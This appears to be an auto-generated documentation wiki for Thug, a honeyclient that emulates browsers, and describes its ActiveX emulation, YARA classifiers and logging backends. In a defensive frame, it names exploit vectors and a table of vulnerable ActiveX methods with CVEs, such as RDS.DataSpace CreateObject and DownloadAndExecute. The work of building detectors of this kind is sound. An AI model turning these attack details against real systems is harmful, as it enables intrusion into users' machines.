| `GetUserName()` | Random alphanumeric string |

Sources: [thug/ActiveX/modules/WinNTSystemInfo.py]()

---

### System.* .NET Interop Modules

A set of modules under `thug/ActiveX/modules/System/` emulates .NET COM-callable wrappers. These are used by `DotNetToJScript`-style loaders (see `tests/samples/exploits/mimikatz.js`).

```mermaid
graph TD
    SYS["thug/ActiveX/modules/System/"]
    SYS --> TEXT["Text/\nASCIIEncoding"]
    SYS --> SEC["Security/Cryptography/\nFromBase64Transform"]
    SYS --> IO["IO/\nMemoryStream"]
    SYS --> RT["Runtime/Serialization/Formatters/Binary/\nBinaryFormatter"]
    SYS --> COL["Collections/"]

    TEXT --> T1["GetByteCount_2(chars)\nGetBytes_4(chars)"]
    SEC --> S1["TransformFinalBlock(buffer, offset, count)\n→ base64 decode"]
    RT --> R1["Deserialize_2(buf)\n→ Delegate(data)"]
```

These objects are instantiated the same way as any other ActiveX object via ProgID strings like `System.Text.ASCIIEncoding` or `System.Security.Cryptography.FromBase64Transform`.

Sources: [thug/ActiveX/modules/System/__init__.py](), [thug/ActiveX/modules/System/Text/ASCIIEncoding.py](), [thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py](), [thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py]()

---

## RDS.DataSpace — CreateObject Proxy

**ProgIDs**: `rdsdataspace`, `rds.dataspace`  
**CLSIDs**: `BD96C556-65A3-11D0-983A-00C04FC29E36` and 12 additional aliases [thug/ActiveX/CLSID.py:921-947]()

`RDSDataSpace.CreateObject(progId, server)` is a common exploit vector that calls `_ActiveXObject(window, progId)` to instantiate arbitrary COM objects. It is included because attackers use it to bypass Object tag restrictions.

---

## Exploit-Detection Modules

Beyond utility objects, the majority of entries in the CLSID list are purely defensive: they emulate historically vulnerable third-party ActiveX controls for the purpose of detecting exploitation attempts. Each emulation module logs a behavior warning and/or exploit event when a known-dangerous method is called or a property is set with an oversized value.

**Sample of emulated exploit targets:**

| Object | Key vulnerable method / property | CVE / Notes |
|---|---|---|
| `NCTAudioFile2` | `SetFormatLikeSample` | Stack overflow |
| `VLC` | `getVariable`, `setVariable`, `addTarget` | Overflow |
| `RealPlayer` | `Import`, `PlayerProperty` | Overflow |
| `DirectShow` | `data` (property setter) | `MPEG2TuneRequest` stack overflow |
| `JavaDeploymentToolkit` | `launch`, `launchApp` | CVE-2013-2416 |
| `MicrosoftXMLDOM` | `loadXML` | `res://` path disclosure |
| `OfficeOCX` | `OpenWebFile` | Redirect exploit |
| `MacrovisionFlexNet` | `AddFile`, `DownloadAndExecute` | Arbitrary download/execute |
| `WMEncProfileManager` | `GetDetailsString` | CVE-2008-3008 |

The full list comprises over 80 entries. See the exploit test suite at [tests/functional/test_exploits.py]() for the complete set of covered samples.

---

## Integration with the Analysis Pipeline

```mermaid
flowchart TD
    JS2["JavaScript in V8 context\nnew ActiveXObject('...')"]
    INST["_ActiveXObject(window, progid)\n(thug/ActiveX/ActiveX.py)"]
    REG["CLSID registry lookup\n(thug/ActiveX/CLSID.py)"]
    PYOBJ["Dynamic Python object\nattrs + methods + funcattrs"]

    METH["Method / property access"]
    LOG["log.ThugLogging\n.add_behavior_warn()\n.log_exploit_event()"]
    NAV["_window._navigator.fetch()\n→ HTTPSession"]
    MIME["log.MIMEHandler.get_handler()\n→ content dispatch"]
    DFT["DOM.DFT.DFT(window).run()\n→ recursive analysis"]
    CLASS["log.TextClassifier / HTMLClassifier\n→ YARA classification"]

    JS2 --> INST
    INST --> REG
    REG --> PYOBJ
    PYOBJ --> METH
    METH --> LOG
    METH --> NAV
    NAV --> MIME
    NAV --> DFT
    METH --> CLASS
```

- Behavioral events are sent to `ThugLogging.add_behavior_warn()` and `log_exploit_event()`.
- Network calls pass through `Navigator.fetch()` which uses the same `HTTPSession` as the main page load (see [HTTP Session and Networking](#4.3)).
- Downloaded content is re-fed into `DFT` or `MIMEHandler` for further analysis (see [MIME Content Handling](#5.3)).
- Text content written to `TextStream` is submitted to `TextClassifier` on `Close()` (see [Content Classification](#6)).

Sources: [thug/ActiveX/modules/MicrosoftXMLHTTP.py:86-183](), [thug/ActiveX/modules/WScriptShell.py:27-50](), [thug/ActiveX/modules/TextStream.py:141-159]()

---

# Page: Content Classification

# Content Classification

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [docs/source/api.rst](docs/source/api.rst)
- [tests/ThugAPI/test_ThugAPI.py](tests/ThugAPI/test_ThugAPI.py)
- [tests/ThugAPI/test_abstractmethod.py](tests/ThugAPI/test_abstractmethod.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/Classifier/BaseClassifier.py](thug/Classifier/BaseClassifier.py)
- [thug/Classifier/CookieClassifier.py](thug/Classifier/CookieClassifier.py)
- [thug/Classifier/HTMLClassifier.py](thug/Classifier/HTMLClassifier.py)
- [thug/Classifier/ImageClassifier.py](thug/Classifier/ImageClassifier.py)
- [thug/Classifier/JSClassifier.py](thug/Classifier/JSClassifier.py)
- [thug/Classifier/SampleClassifier.py](thug/Classifier/SampleClassifier.py)
- [thug/Classifier/TextClassifier.py](thug/Classifier/TextClassifier.py)
- [thug/Classifier/URLClassifier.py](thug/Classifier/URLClassifier.py)
- [thug/Classifier/VBSClassifier.py](thug/Classifier/VBSClassifier.py)
- [thug/ThugAPI/IThugAPI.py](thug/ThugAPI/IThugAPI.py)
- [thug/ThugAPI/ThugAPI.py](thug/ThugAPI/ThugAPI.py)
- [thug/ThugAPI/ThugOpts.py](thug/ThugAPI/ThugOpts.py)
- [thug/ThugAPI/abstractmethod.py](thug/ThugAPI/abstractmethod.py)
- [thug/thug.py](thug/thug.py)

</details>



This page documents Thug's YARA-based content classification and filtering system. It covers `BaseClassifier`, the eight specialized classifier classes, rule and filter file loading, custom callbacks, and domain whitelisting. For information on how classification results are persisted to MongoDB, Elasticsearch, or JSON, see the Logging System [7](). For browser emulation context that produces the content being classified, see Core Analysis Engine [4]().

---

## Architecture Overview

All classifiers share a common base and are instantiated as module-level attributes on the `log` object during `ThugAPI` initialization.

**Diagram: Classifier Class Hierarchy**

```mermaid
classDiagram
    class BaseClassifier {
        +list matches
        +dict custom_classifiers
        +dict _rules
        +dict _filters
        +int rules_namespace_id
        +int filters_namespace_id
        +init_rules()
        +init_filters()
        +add_rule(rule_file)
        +add_filter(filter_file)
        +discard_url_match(url, match)
        +discard_meta_domain_whitelist(url, values)
        +add_customclassifier(method)
        +reset_customclassifiers()
        +reset_matches()
    }
    class HTMLClassifier {
        +_classifier = "HTML Classifier"
        +default_rule_file = "rules/htmlclassifier.yar"
        +default_filter_file = "rules/htmlfilter.yar"
        +classify(url, html)
    }
    class JSClassifier {
        +_classifier = "JS Classifier"
        +default_rule_file = "rules/jsclassifier.yar"
        +default_filter_file = "rules/jsfilter.yar"
        +classify(url, js)
    }
    class VBSClassifier {
        +_classifier = "VBS Classifier"
        +default_rule_file = "rules/vbsclassifier.yar"
        +default_filter_file = "rules/vbsfilter.yar"
        +classify(url, vbs)
    }
    class URLClassifier {
        +_classifier = "URL Classifier"
        +default_rule_file = "rules/urlclassifier.yar"
        +default_filter_file = "rules/urlfilter.yar"
        +classify(url)
    }
    class SampleClassifier {
        +_classifier = "Sample Classifier"
        +default_rule_file = "rules/sampleclassifier.yar"
        +default_filter_file = "rules/samplefilter.yar"
        +classify(url, sample)
    }
    class CookieClassifier {
        +_classifier = "Cookie Classifier"
        +default_rule_file = "rules/cookieclassifier.yar"
        +default_filter_file = "rules/cookiefilter.yar"
        +classify(url, cookie)
    }
    class TextClassifier {
        +_classifier = "Text Classifier"
        +default_rule_file = "rules/textclassifier.yar"
        +default_filter_file = "rules/textfilter.yar"
        +classify(url, text)
    }
    class ImageClassifier {
        +_classifier = "Image Classifier"
        +default_rule_file = "rules/imageclassifier.yar"
        +default_filter_file = "rules/imagefilter.yar"
        +classify(url, image)
    }

    BaseClassifier <|-- HTMLClassifier
    BaseClassifier <|-- JSClassifier
    BaseClassifier <|-- VBSClassifier
    BaseClassifier <|-- URLClassifier
    BaseClassifier <|-- SampleClassifier
    BaseClassifier <|-- CookieClassifier
    BaseClassifier <|-- TextClassifier
    BaseClassifier <|-- ImageClassifier
```

Sources: [thug/Classifier/BaseClassifier.py](), [thug/Classifier/HTMLClassifier.py](), [thug/Classifier/JSClassifier.py](), [thug/Classifier/URLClassifier.py](), [thug/Classifier/VBSClassifier.py](), [thug/Classifier/SampleClassifier.py](), [thug/Classifier/CookieClassifier.py](), [thug/Classifier/TextClassifier.py](), [thug/Classifier/ImageClassifier.py]()

---

## Specialized Classifiers

Each classifier is registered on the `log` object at startup and has a corresponding entry in `ThugAPI.classifiers_map`.

| Key in `classifiers_map` | `log` attribute | Class | Input type |
|---|---|---|---|
| `"html"` | `log.HTMLClassifier` | `HTMLClassifier` | HTML page source |
| `"js"` | `log.JSClassifier` | `JSClassifier` | JavaScript source |
| `"vbs"` | `log.VBSClassifier` | `VBSClassifier` | VBScript source |
| `"url"` | `log.URLClassifier` | `URLClassifier` | URL string |
| `"sample"` | `log.SampleClassifier` | `SampleClassifier` | Binary file bytes |
| `"cookie"` | `log.CookieClassifier` | `CookieClassifier` | Cookie string |
| `"text"` | `log.TextClassifier` | `TextClassifier` | Plain text content |
| `"image"` | `log.ImageClassifier` | `ImageClassifier` | Image bytes |

Sources: [thug/ThugAPI/ThugAPI.py:103-122]()

---

## BaseClassifier

`BaseClassifier` in [thug/Classifier/BaseClassifier.py]() provides all shared mechanics. Subclasses declare `default_rule_file`, `default_filter_file`, and `_classifier` as class attributes. They implement `classify()`.

### Rule and Filter Loading

`BaseClassifier` maintains two parallel namespace maps — one for classification rules and one for filter rules. Each loaded file occupies a distinct YARA namespace to prevent identifier collisions.

**Diagram: YARA Namespace Accumulation**

```mermaid
flowchart LR
    subgraph "init_rules()"
        DR["default_rule_file\ne.g. rules/htmlclassifier.yar"]
        NS0["_rules['namespace0'] = path"]
        C0["yara.compile(filepaths=_rules)"]
        DR --> NS0 --> C0
    end

    subgraph "add_rule(rule_file)"
        NF["rule_file path"]
        NSN["_rules['namespaceN'] = path\nrules_namespace_id += 1"]
        CN["yara.compile(filepaths=_rules)\n(recompiles all)"]
        NF --> NSN --> CN
    end

    subgraph "init_filters()"
        DF["default_filter_file\ne.g. rules/htmlfilter.yar"]
        FNS0["_filters['namespace0'] = path"]
        FC0["yara.compile(filepaths=_filters)"]
        DF --> FNS0 --> FC0
    end

    subgraph "add_filter(filter_file)"
        FF["filter_file path"]
        FNSN["_filters['namespaceN'] = path\nfilters_namespace_id += 1"]
        FCN["yara.compile(filepaths=_filters)"]
        FF --> FNSN --> FCN
    end
```

Sources: [thug/Classifier/BaseClassifier.py:41-111]()

- Default rule/filter files are resolved relative to `log.configuration_path`. If the file does not exist, a warning is emitted and no rules are loaded.
- Each call to `add_rule()` or `add_filter()` increments the namespace counter and recompiles the full set.

### Domain Whitelisting

`discard_meta_domain_whitelist(url, values)` [thug/Classifier/BaseClassifier.py:113-140]() is called when a YARA rule match contains a `domain_whitelist` metadata field. It:

1. Parses the URL with `urlparse` and extracts the `netloc`, stripping any port.
2. Splits `values` on commas and iterates over each domain entry.
3. Returns `True` (discard the match) if the URL's netloc equals the domain or ends with `.{domain}`, handling both bare domains and leading-dot patterns.

This allows YARA rules to carry inline whitelists of known-benign domains where a signature may produce false positives.

### Custom Classifier Callbacks

`add_customclassifier(method)` stores a callable in `self.custom_classifiers`. When `classify()` encounters a confirmed match, it invokes all registered callbacks in addition to the built-in logging path. `reset_customclassifiers()` clears the dict.

Sources: [thug/Classifier/BaseClassifier.py]()

---

## Classification Flow

**Diagram: classify() Execution Path (HTML example)**

```mermaid
flowchart TD
    INPUT["classify(url, html)"]
    IGNORE["HTMLInspector.check_ignore_handler(html)\n(HTMLClassifier only)"]
    YARAMATCH["self.rules.match(data=content)"]
    DEDUP["(url, match) in self.matches?"]
    FILTER["discard_url_match(url, match)\n(runs self.filters against url)"]
    META["match.meta has domain_whitelist?\ndiscard_meta_domain_whitelist(url, values)"]
    LOG["log.ThugLogging.log_classifier(url, match, ...)"]
    CUSTOM["Invoke custom_classifiers callbacks"]

    INPUT --> IGNORE
    IGNORE -->|"not ignored"| YARAMATCH
    IGNORE -->|"ignored"| END["return"]
    YARAMATCH --> DEDUP
    DEDUP -->|"already seen"| YARAMATCH
    DEDUP -->|"new match"| FILTER
    FILTER -->|"filtered"| YARAMATCH
    FILTER -->|"not filtered"| META
    META -->|"whitelisted"| YARAMATCH
    META -->|"not whitelisted"| LOG
    LOG --> CUSTOM
    CUSTOM --> YARAMATCH
```

Sources: [thug/Classifier/HTMLClassifier.py:33-80](), [thug/Classifier/BaseClassifier.py:87-165]()

The `HTMLClassifier.classify()` has an additional pre-check via `log.HTMLInspector.check_ignore_handler(html)` before running YARA. Other classifiers skip this step.

### YARA Rule Metadata

YARA rules used with Thug can embed metadata fields that influence match handling:

| Metadata key | Effect |
|---|---|
| `domain_whitelist` | Comma-separated list of domains; match is discarded if URL belongs to any listed domain |
| `etag` | HTTP ETag value associated with the rule; stored and logged alongside the match to identify specific cached resource versions |

---

## Integration with ThugAPI

**Diagram: ThugAPI → Classifier Wiring**

```mermaid
flowchart LR
    subgraph "ThugAPI.__init_classifiers()"
        INIT["log.HTMLClassifier = HTMLClassifier()\nlog.JSClassifier = JSClassifier()\nlog.VBSClassifier = VBSClassifier()\nlog.URLClassifier = URLClassifier()\nlog.SampleClassifier = SampleClassifier()\nlog.TextClassifier = TextClassifier()\nlog.CookieClassifier = CookieClassifier()\nlog.ImageClassifier = ImageClassifier()"]
        MAP["classifiers_map = {\n 'html': log.HTMLClassifier,\n 'js': log.JSClassifier, ...\n}"]
        INIT --> MAP
    end

    subgraph "ThugAPI Public Methods"
        AR["add_htmlclassifier(rule)\nadd_jsclassifier(rule)\nadd_urlclassifier(rule)\n..."]
        AF["add_htmlfilter(f)\nadd_jsfilter(f)\nadd_urlfilter(f)\n..."]
        ACC["add_customclassifier(cls_type, method)"]
        RCC["reset_customclassifiers()"]
        RCM["__reset_classifiers_matches()\ncalled at start of run_local/run_remote"]
    end

    MAP --> AR
    MAP --> AF
    MAP --> ACC
    MAP --> RCC
    MAP --> RCM
```

Sources: [thug/ThugAPI/ThugAPI.py:103-122](), [thug/ThugAPI/ThugAPI.py:387-462]()

### Method Reference

| ThugAPI method | Delegates to | Effect |
|---|---|---|
| `add_htmlclassifier(rule)` | `log.HTMLClassifier.add_rule(rule)` | Appends a YARA rule file to HTML classification |
| `add_urlclassifier(rule)` | `log.URLClassifier.add_rule(rule)` | Appends a YARA rule file to URL classification |
| `add_jsclassifier(rule)` | `log.JSClassifier.add_rule(rule)` | Appends a YARA rule file to JS classification |
| `add_vbsclassifier(rule)` | `log.VBSClassifier.add_rule(rule)` | Appends a YARA rule file to VBS classification |
| `add_sampleclassifier(rule)` | `log.SampleClassifier.add_rule(rule)` | Appends a YARA rule file to sample classification |
| `add_cookieclassifier(rule)` | `log.CookieClassifier.add_rule(rule)` | Appends a YARA rule file to cookie classification |
| `add_textclassifier(rule)` | `log.TextClassifier.add_rule(rule)` | Appends a YARA rule file to text classification |
| `add_imageclassifier(rule)` | `log.ImageClassifier.add_rule(rule)` | Appends a YARA rule file to image classification |
| `add_htmlfilter(f)` | `log.HTMLClassifier.add_filter(f)` | Appends a YARA filter file to HTML filtering |
| `add_urlfilter(f)` | `log.URLClassifier.add_filter(f)` | Appends a YARA filter file to URL filtering |
| *(and so on for each type)* | | |
| `add_customclassifier(cls_type, method)` | `classifiers_map[cls_type].add_customclassifier(method)` | Registers a Python callback for a specific classifier type |
| `reset_customclassifiers()` | All classifiers | Clears all custom callbacks from every classifier |

The CLI equivalents are `--htmlclassifier`, `--urlclassifier`, `--jsclassifier`, etc. (accepting comma-separated file paths) and `--htmlfilter`, `--urlfilter`, etc. These are defined in [thug/thug.py:376-430]().

### Match Lifecycle

At the start of each `run_local()` or `run_remote()` call, `__reset_classifiers_matches()` is called [thug/ThugAPI/ThugAPI.py:460-462](), which invokes `reset_matches()` on every classifier. This empties the `self.matches` list so that deduplication is session-scoped, not global.

---

## Configuration Path for Default Rules

Default rule and filter files are resolved against `log.configuration_path`, which is set during `ThugAPI.__init_conf()`. The standard layout expects files at paths such as:

```
<configuration_path>/rules/htmlclassifier.yar
<configuration_path>/rules/htmlfilter.yar
<configuration_path>/rules/jsclassifier.yar
<configuration_path>/rules/jsfilter.yar
... (one pair per classifier)
```

If a default file does not exist at the expected path, `init_rules()` or `init_filters()` emits a warning and leaves `self.rules` / `self.filters` uninitialized. The classifier will then produce no matches until at least one rule file is successfully loaded via `add_rule()` or `add_filter()`.

Sources: [thug/Classifier/BaseClassifier.py:41-85]()

---

## Custom Classifier Usage Example

The test suite demonstrates the full configuration pattern:

```python
# From tests/functional/test_classifiers.py
thug.reset_customclassifiers()
thug.add_customclassifier("html", self.catchall)
thug.add_customclassifier("url", self.catchall)
thug.add_customclassifier("js", self.catchall)
thug.add_customclassifier("vbs", self.catchall)
thug.add_customclassifier("sample", self.catchall)
thug.add_customclassifier("cookie", self.catchall)
thug.add_customclassifier("text", self.catchall)
thug.add_customclassifier("image", self.catchall)

thug.add_htmlclassifier("/path/to/html_signature_12.yar")
thug.add_imageclassifier("/path/to/image_signature_14.yar")
thug.add_imageclassifier("/path/to/image_signature_15.yar")
```

A custom classifier callback receives the same arguments as the built-in logging call. If `cls_type` is not one of the eight valid keys, `add_customclassifier()` emits a warning and is a no-op [thug/ThugAPI/ThugAPI.py:435-442]().

Sources: [thug/ThugAPI/ThugAPI.py:435-446](), [tests/functional/test_classifiers.py:51-90]()

---

# Page: Logging System

# Logging System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/Logging/BaseLogging.py](thug/Logging/BaseLogging.py)
- [thug/Logging/Features.py](thug/Logging/Features.py)
- [thug/Logging/SampleLogging.py](thug/Logging/SampleLogging.py)
- [thug/Logging/ThugLogging.py](thug/Logging/ThugLogging.py)
- [thug/Logging/modules/ElasticSearch.py](thug/Logging/modules/ElasticSearch.py)
- [thug/Logging/modules/JSON.py](thug/Logging/modules/JSON.py)
- [thug/Logging/modules/Mapper.py](thug/Logging/modules/Mapper.py)
- [thug/Logging/modules/MongoDB.py](thug/Logging/modules/MongoDB.py)

</details>



This page documents the `ThugLogging` subsystem: its architecture, the data types it records, the dispatch mechanism that routes log calls to multiple backends, and the support classes that underpin it. For details on the individual backends, see [MongoDB Logging](#7.1), [ElasticSearch Logging](#7.2), and [JSON Logging](#7.3). For information on the classifiers that feed data into this subsystem, see [Content Classification](#6).

---

## Architecture Overview

`ThugLogging` acts as a central aggregator and dispatcher. It receives structured events from the core analysis engine and forwards them simultaneously to all enabled logging backends. Backends are loaded at initialization time based on `thug.conf` and the active `ThugOpts` flags.

**Logging Subsystem — Component Relationships**

```mermaid
graph TD
    TL["ThugLogging\nthug/Logging/ThugLogging.py"]
    BL["BaseLogging\nthug/Logging/BaseLogging.py"]
    SL["SampleLogging\nthug/Logging/SampleLogging.py"]
    FT["Features\nthug/Logging/Features.py"]
    LM["LoggingModules\nthug/Logging/LoggingModules.py"]
    MOD_MONGO["MongoDB\nthug/Logging/modules/MongoDB.py"]
    MOD_JSON["JSON\nthug/Logging/modules/JSON.py"]
    MOD_ES["ElasticSearch\nthug/Logging/modules/ElasticSearch.py"]
    MAP["Mapper\nthug/Logging/modules/Mapper.py"]
    EG["ExploitGraph\nthug/Logging/modules/ExploitGraph.py"]
    ANA["Analysis modules\nAWIS, Favicon, HoneyAgent, Screenshot, Shellcode, ContextAnalyzer"]

    TL -->|"inherits"| BL
    TL -->|"inherits"| SL
    TL -->|"owns"| FT
    TL -->|"reads"| LM
    LM -->|"instantiates"| MOD_MONGO
    LM -->|"instantiates"| MOD_JSON
    LM -->|"instantiates"| MOD_ES
    MOD_ES -->|"inherits"| MOD_JSON
    MOD_MONGO -->|"uses"| EG
    MOD_JSON -->|"uses"| MAP
    TL -->|"owns references to"| ANA
```

Sources: [thug/Logging/ThugLogging.py:46-76](), [thug/Logging/BaseLogging.py:29-94](), [thug/Logging/SampleLogging.py:32-176]()

---

## Class Hierarchy

```mermaid
classDiagram
    class BaseLogging {
        +baseDir
        +set_basedir(url)
        +set_absbasedir(basedir)
        +check_module(module, config)
    }
    class SampleLogging {
        +types: tuple
        +is_pe(data)
        +is_pdf(data)
        +is_elf(data)
        +is_jar(data)
        +is_swf(data)
        +is_doc(data)
        +is_rtf(data)
        +is_cab(data)
        +get_sample_type(data)
        +build_sample(data, url, sampletype)
    }
    class ThugLogging {
        +modules: dict
        +formats: set
        +url: str
        +baseDir
        +AWIS
        +Favicon
        +Features
        +HoneyAgent
        +Screenshot
        +Shellcode
        +resolve_method(name)
        +set_url(url)
        +add_behavior_warn(...)
        +add_code_snippet(...)
        +log_file(data, url, params, sampletype)
        +log_event()
        +log_connection(source, destination, method, flags)
        +log_location(url, data, flags)
        +log_exploit_event(url, module, description, cve, data, forward)
        +log_classifier(classifier, url, rule, tags, meta)
        +log_certificate(url, certificate)
        +log_redirect(response, window)
        +log_favicon(url, favicon)
        +log_screenshot(url, screenshot)
        +store_content(dirname, filename, content)
    }
    BaseLogging <|-- ThugLogging
    SampleLogging <|-- ThugLogging
```

Sources: [thug/Logging/ThugLogging.py:46-493](), [thug/Logging/BaseLogging.py:29-94](), [thug/Logging/SampleLogging.py:32-176]()

---

## ThugLogging — The Orchestrator

`ThugLogging` is instantiated once per analysis session and attached to the global `log` namespace as `log.ThugLogging`. Its responsibilities are:

1. **Loading backends** — reads `thug.conf` via `__init_config`, iterates `LoggingModules`, and instantiates each enabled module.
2. **Dispatching log calls** — `resolve_method(name)` walks all active modules and collects any method named `name`. Results are cached in `methods_cache` to avoid repeated attribute lookups.
3. **Orchestrating analysis modules** — holds references to `AWIS`, `Favicon`, `HoneyAgent`, `Screenshot`, and `Shellcode` and calls them at the right points in the analysis lifecycle.
4. **Managing flat-file storage** — `store_content(dirname, filename, content)` writes arbitrary binary content to disk when `file_logging` is enabled.

### Initialization Sequence

```mermaid
sequenceDiagram
    participant T as "ThugLogging.__init__"
    participant B as "BaseLogging.__init__"
    participant S as "SampleLogging.__init__"
    participant IC as "__init_config"
    participant LM as "LoggingModules"
    participant MOD as "Module (MongoDB/JSON/ES)"

    T->>B: "BaseLogging.__init__(self)"
    T->>S: "SampleLogging.__init__(self)"
    T->>IC: "__init_config()"
    IC->>LM: "iterate LoggingModules.items()"
    LM-->>IC: "(name, module_class)"
    IC->>IC: "check_module(name, config)"
    IC->>MOD: "module()"
    MOD-->>IC: "module instance"
    IC-->>T: "self.modules populated"
```

Sources: [thug/Logging/ThugLogging.py:49-130]()

### Method Dispatch Pattern

Every public logging call in `ThugLogging` follows the same pattern:

```python
for m in self.resolve_method("log_connection"):
    m(source, destination, method, flags)
```

`resolve_method` looks up the method name on each active module in `self.modules`, caches the list, and returns it. This means adding or removing a backend requires no changes to `ThugLogging` itself.

Sources: [thug/Logging/ThugLogging.py:132-144]()

---

## Base Classes

### BaseLogging

`BaseLogging` manages the on-disk log directory (`baseDir`) used by the flat-file mode.

| Method | Purpose |
|---|---|
| `set_basedir(url)` | Creates `thug-logs/<md5(url)>/<timestamp>/` under `THUG_LOGBASE` env var or cwd. Also appends an entry to `thug.csv`. |
| `set_absbasedir(basedir)` | Sets `baseDir` to an explicit path, creating it if needed. |
| `check_module(module, config)` | Returns `True` if the module flag in `ThugOpts` is truthy and the `[module] enable` key in `thug.conf` is `true`. |

The `THUG_LOGBASE` environment variable overrides the base directory location. If the current working directory is not writable, a `tempfile.mkdtemp()` fallback is used.

Sources: [thug/Logging/BaseLogging.py:29-94]()

### SampleLogging

`SampleLogging` provides binary file type detection and fingerprinting. It is used by `ThugLogging.log_file` to classify downloaded content before storing it.

**Supported sample types:**

| Type | Detection method | Max size |
|---|---|---|
| `PE` | `pefile.PE()` parse attempt | 32 MB |
| `ELF` | `\x7fELF` magic bytes | 32 MB |
| `PDF` | `%PDF` within first 1 KB | 32 MB |
| `JAR` | ZIP with `.class` entries | 32 MB |
| `SWF` | `CWS` or `FWS` magic bytes | 32 MB |
| `DOC` | MIME type via libmagic | 32 MB |
| `RTF` | MIME type via libmagic | 32 MB |
| `CAB` | `MSCF` magic bytes | 32 MB |

`build_sample(data, url, sampletype)` produces a dict with: `type`, `md5`, `sha1`, `sha256`, `ssdeep`, `imphash` (PE only), `url` (if provided), and `data` (base64-encoded).

Sources: [thug/Logging/SampleLogging.py:32-176]()

---

## Logging Modules

The active set of modules is determined at startup by `LoggingModules` (defined in `thug/Logging/LoggingModules.py`) and gated by `BaseLogging.check_module`.

**Module Selection Logic**

```mermaid
flowchart TD
    A["__init_config reads thug.conf"]
    B{"check_module(name, config)"}
    C["ThugOpts.<name>_logging truthy?"]
    D["config[name][enable] == True?"]
    E["Instantiate module()"]
    F["Skip module"]

    A --> B
    B --> C
    C -->|"No"| F
    C -->|"Yes"| D
    D -->|"No"| F
    D -->|"Yes"| E
```

### Module Comparison

| Module | Class | Storage | Enabled by |
|---|---|---|---|
| `mongodb` | `MongoDB` | MongoDB collections + GridFS | `thug.conf [mongodb] enable: true` |
| `json` | `JSON` | In-memory + optional file | `--json-logging` / `ThugOpts.json_logging` |
| `elasticsearch` | `ElasticSearch` (inherits `JSON`) | ES index | `--elasticsearch-logging` / `ThugOpts.elasticsearch_logging` |

`ElasticSearch` extends `JSON` directly — it accumulates the same in-memory `data` dict and at `export()` time pushes it as a single document to the configured ES index.

Sources: [thug/Logging/modules/MongoDB.py:36-568](), [thug/Logging/modules/JSON.py:36-439](), [thug/Logging/modules/ElasticSearch.py:37-88]()

---

## Data Types Recorded

The following table maps each logical data type to the `ThugLogging` method that produces it and the storage key used in `JSON` and MongoDB.

| Data type | ThugLogging method | JSON key / MongoDB collection |
|---|---|---|
| Behavior warning | `add_behavior_warn` | `behavior` / `behaviors` |
| Code snippet | `add_code_snippet` | `code` / `codes` |
| Shellcode snippet | `add_shellcode_snippet` | `code` / `codes` |
| HTTP connection/redirect | `log_connection` | `connections` / `connections` |
| URL location (content metadata) | `log_location` | `locations` / `locations` |
| Downloaded sample | `log_file` → `__log_file` | `files` / `samples` |
| Exploit event | `log_exploit_event` | `exploits` / `exploits` |
| YARA classifier match | `log_classifier` | `classifiers` / `classifiers` |
| SSL/TLS certificate | `log_certificate` | _(MongoDB only)_ / `certificates` |
| Cookie | `log_cookies` | `cookies` / `cookies` |
| Favicon dhash | `log_favicon` | `favicons` / `favicons` |
| Page screenshot (PDF) | `log_screenshot` | `screenshots` / `screenshots` |
| OCR image result | `log_image_ocr` | `images` / `images` |
| AWIS report | _(via `set_url`)_ | `awis` / `awis` |
| HoneyAgent report | `log_honeyagent` | _(file)_ / `honeyagent` |
| Exploit graph | _(via `log_event`)_ | _(SVG file)_ / `graphs` |
| JSON full report | _(via `log_event` → `export`)_ | _(file)_ / `json` |

Sources: [thug/Logging/ThugLogging.py:165-492](), [thug/Logging/modules/JSON.py:54-94](), [thug/Logging/modules/MongoDB.py:83-101]()

